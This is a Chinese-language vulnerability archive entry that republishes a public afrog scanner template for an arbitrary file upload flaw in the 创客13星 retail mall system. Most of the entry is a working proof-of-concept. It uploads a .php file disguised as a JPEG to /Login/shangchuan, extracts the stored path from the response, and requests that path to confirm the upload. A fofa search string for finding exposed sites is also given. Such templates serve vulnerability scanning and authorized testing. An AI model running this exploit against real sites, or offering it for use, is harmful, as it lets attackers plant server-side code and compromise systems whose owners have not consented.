---
title: 'chuangke-shangchuan-fileupload: 创客13星零售商城系统前台任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 创客13星零售商城系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chuangke-shangchuan-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/wEPU8fADMNaIqSLZ9W7674K1x_ZoIJjqAct8kugahPkQFflOqpa_msaVtM_F4K3TqJTi1SwD-82hXEqRKk53D2j3d3daRhhSiMADYpLSg6RkstS7M1kC5_TQv9BYXqX3gGt1HzWBGc__zZjqHJD5nYFqf_O56g
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%88%9B%E5%AE%A213%E6%98%9F%E9%9B%B6%E5%94%AE%E5%95%86%E5%9F%8E%E7%B3%BB%E7%BB%9F/%E5%88%9B%E5%AE%A213%E6%98%9F%E9%9B%B6%E5%94%AE%E5%95%86%E5%9F%8E%E7%B3%BB%E7%BB%9F%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7621.html
- https://cn-sec.com/archives/2981299.html
- https://gitea.com/Run0nceEx/POC/src/branch/main/%E5%88%9B%E5%AE%A213%E6%98%9F%E9%9B%B6%E5%94%AE%E5%95%86%E5%9F%8E%E7%B3%BB%E7%BB%9F
- https://cn-sec.com/archives/2986676.html
- https://github.com/admin772/POC
---

# chuangke-shangchuan-fileupload: 创客13星零售商城系统前台任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wEPU8fADMNaIqSLZ9W7674K1x_ZoIJjqAct8kugahPkQFflOqpa_msaVtM_F4K3TqJTi1SwD-82hXEqRKk53D2j3d3daRhhSiMADYpLSg6RkstS7M1kC5_TQv9BYXqX3gGt1HzWBGc__zZjqHJD5nYFqf_O56g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：创客13星零售商城系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

创客13星零售商城系统前台任意文件上传漏洞fofa: "/Public/Xin/static/css/iconfont.css"

## PoC

```yaml
id: chuangke-shangchuan-fileupload
info:
  name: 创客13星零售商城系统前台任意文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    创客13星零售商城系统前台任意文件上传漏洞
    fofa: "/Public/Xin/static/css/iconfont.css"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkzODY2ODA0OA==&mid=2247485436&idx=2&sn=c39a8b216a2be815a641702c1c24b99d
  tags: chuangke,fileupload
  created: 2025/03/19

set:
  randstr: randomLowercase(8)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /Login/shangchuan
      headers:
        Content-Type: multipart/form-data; boundary=--------{{rboundary}}
      body: |

        ----------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{randstr}}.php"
        Content-Type: image/jpeg

        <%out.println("{{randstr}}");%>
        ----------{{rboundary}}--
    expression: response.status == 200 && response.body.bcontains(b'code') && response.body.bcontains(b'"re":')
    output:
      search: '"\"re\":\"(?P<re>.*?)\"".bsubmatch(response.body)'
      re: replaceAll(search["re"], "\\", "")

  r1:
    request:
      method: GET
      path: "{{re}}"
    expression: response.status == 200 && response.body.bcontains(bytes(randstr))
expression: r0()&& r1()
```

独立文件：[`pocs/2025/2025_chuangke-shangchuan-fileupload-创客13星零售商城系统前台任意文件上传漏洞.yaml`](../../pocs/2025/2025_chuangke-shangchuan-fileupload-创客13星零售商城系统前台任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chuangke-shangchuan-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%88%9B%E5%AE%A213%E6%98%9F%E9%9B%B6%E5%94%AE%E5%95%86%E5%9F%8E%E7%B3%BB%E7%BB%9F/%E5%88%9B%E5%AE%A213%E6%98%9F%E9%9B%B6%E5%94%AE%E5%95%86%E5%9F%8E%E7%B3%BB%E7%BB%9F%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7621.html
- https://cn-sec.com/archives/2981299.html
- https://gitea.com/Run0nceEx/POC/src/branch/main/%E5%88%9B%E5%AE%A213%E6%98%9F%E9%9B%B6%E5%94%AE%E5%95%86%E5%9F%8E%E7%B3%BB%E7%BB%9F
- https://cn-sec.com/archives/2986676.html
- https://github.com/admin772/POC
